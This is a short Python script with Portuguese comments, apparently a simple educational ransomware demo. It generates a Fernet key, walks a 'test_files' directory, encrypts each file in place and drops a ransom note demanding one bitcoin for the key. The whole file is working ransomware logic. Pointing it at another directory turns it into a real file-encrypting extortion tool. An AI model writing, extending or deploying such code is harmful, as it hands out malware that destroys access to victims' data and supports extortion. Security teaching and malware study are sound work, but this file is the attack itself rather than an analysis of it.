import os
from cryptography.fernet import Fernet

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w", encoding="utf-8") as msg_file:
        msg_file.write("Seus arquivos foram criptografados!\n")
        msg_file.write("Envie 1 bitcoin para o endereco X e envie o comprovante!\n")
        msg_file.write("Depois disso, enviaremos a chave para voce recuperar seus dados!\n")

# 6. Execucao principal
def main():
    if not os.path.exists("test_files"):
        os.makedirs("test_files", exist_ok=True)
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Script executado!")

if __name__ == "__main__":
    main()